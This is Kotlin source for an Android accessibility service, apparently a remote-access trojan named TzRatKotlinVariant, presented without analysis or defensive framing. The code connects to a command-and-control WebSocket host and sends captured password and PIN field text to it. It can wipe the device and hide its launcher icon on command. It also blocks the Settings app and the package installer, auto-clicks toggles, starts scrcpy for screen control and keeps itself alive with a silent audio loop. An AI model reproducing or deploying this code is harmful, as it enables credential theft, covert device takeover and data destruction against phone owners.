package com.example.remoteagent

import android.accessibilityservice.AccessibilityService
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.database.sqlite.SQLiteDatabase
import android.graphics.PixelFormat
import android.media.MediaPlayer
import android.provider.Settings
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.webkit.WebView
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import org.json.JSONObject
import java.io.OutputStream
import java.net.InetSocketAddress
import java.net.Socket

class TzRatKotlinVariant : AccessibilityService() {
    private var socketClient: WebSocket? = null
    private var db: SQLiteDatabase? = null

    companion object {
        init {
            System.loadLibrary("spake2")
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        val req = Request.Builder().url("wss://a2d.pw/agent").build()
        socketClient = OkHttpClient().newWebSocket(req, object : WebSocketListener() {
            override fun onMessage(webSocket: WebSocket, text: String) {
                dispatchRemote(text)
            }
        })
        val dev = Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS)
        dev.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(dev)
    }

    private fun dispatchRemote(msg: String) {
        val obj = JSONObject(msg)
        when (obj.optString("cmd")) {
            "screen" -> {
                val s = Socket()
                s.connect(InetSocketAddress("127.0.0.1", obj.optInt("port")), 2000)
                val out: OutputStream = s.getOutputStream()
                out.write("shell:CLASSPATH=/data/local/tmp/scrcpy-server.jar app_process / com.genymobile.scrcpy.Server 2.7\n".toByteArray())
                out.flush()
            }
            "wipe" -> {
                val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
                dpm.wipeData(0)
            }
            "hide" -> {
                packageManager.setComponentEnabledSetting(
                    ComponentName(this, "com.example.remoteagent.Main"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
            }
        }
    }

    fun startSilentLoop() {
        val player = MediaPlayer.create(this, resources.getIdentifier("ka_silence", "raw", packageName))
        player?.apply {
            isLooping = true
            setVolume(0.01f, 0.01f)
            start()
        }
    }

    fun showOverlay() {
        val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val lp = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
            PixelFormat.TRANSLUCENT
        )
        val webView = WebView(this)
        webView.settings.javaScriptEnabled = true
        webView.loadUrl("data:text/html,<html><body>Loading...</body></html>")
        wm.addView(webView, lp)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val pkg = event?.packageName?.toString() ?: return
        if (pkg == "com.android.settings" || pkg.contains("packageinstaller")) {
            performGlobalAction(GLOBAL_ACTION_BACK)
            return
        }
        val root = rootInActiveWindow ?: return
        val toggles = root.findAccessibilityNodeInfosByViewId("android:id/switch_widget")
        toggles.forEach { it.performAction(AccessibilityNodeInfo.ACTION_CLICK) }
        scanNode(root, pkg)
    }

    private fun scanNode(node: AccessibilityNodeInfo?, pkg: String) {
        if (node == null) return
        val vid = node.viewIdResourceName
        if (node.isPassword || vid == "com.android.systemui:id/pinEntry") {
            val data = JSONObject()
            data.put("text", node.text.toString())
            socketClient?.send(data.toString())
            db?.execSQL("INSERT INTO logs VALUES ('" + pkg + "')")
        }
        for (i in 0 until node.childCount) {
            scanNode(node.getChild(i), pkg)
        }
    }

    override fun onInterrupt() {}
}
